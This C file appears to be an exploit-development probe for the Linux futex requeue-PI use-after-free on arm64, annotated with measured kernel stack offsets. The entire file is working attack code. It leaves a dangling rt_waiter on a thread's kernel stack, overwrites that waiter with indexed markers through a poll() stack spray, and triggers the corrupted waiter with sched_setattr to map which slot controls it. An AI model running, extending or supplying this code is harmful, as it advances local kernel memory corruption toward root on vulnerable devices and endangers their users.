/* Align the poll write window so it covers waiter+0x00.
 *
 * Measured (T-stack absolute offsets):
 *   do_sys_poll buffer = 0x3b28 .. 0x3c18      (poll: SyS_poll frame 0x50)
 *   waiter base        = 0x3bf0
 * so poll's index for waiter+0x00 is (0x3bf0-0x3b28)/8 = 25 -> fds[25].
 *
 * The earlier dg3 run showed our marker at waiter+0x08 but NOT at +0x00,
 * which means the window was shifted one slot down relative to this model
 * (kernel-side 8-byte adjustment).  Rather than argue about it, this tool
 * writes a DIFFERENT marker into each slot, so one run tells us exactly which
 * index maps to waiter+0x00.
 *
 *   fds[i] = 0xAAAA0000_00000000 + i
 *
 * Then the fault address (or the X27 dump) names the index directly.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_back, g_release;

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);
    g_back = 1;

    struct pollfd fds[30];
    uint8_t *b = (uint8_t *)fds;
    for (int i = 0; i < 30; i++)
        *(uint64_t *)(b + i * 8) = 0xAAAA000000000000ULL + (uint64_t)i;
    /* fd fields must not be wild: use -1 so every entry is "ignore" */
    for (int i = 0; i < 30; i++)
        fds[i].fd = -1;

    poll(fds, 30, 0);

    while (!g_release)
        __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    pthread_t t, o;
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[pa] requeue=%ld errno=%d\n", r, errno);
    for (int i = 0; i < 800 && !g_back; i++)
        usleep(5000);
    printf("[pa] T back=%d; each fds[i] = AAAA0000000000<i>\n", g_back);

    /* Trigger so the kernel dumps X27 (the waiter) -- the dump names the index. */
    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[pa] SURVIVED (no dump)\n");
    fflush(stdout);
    return 0;
}
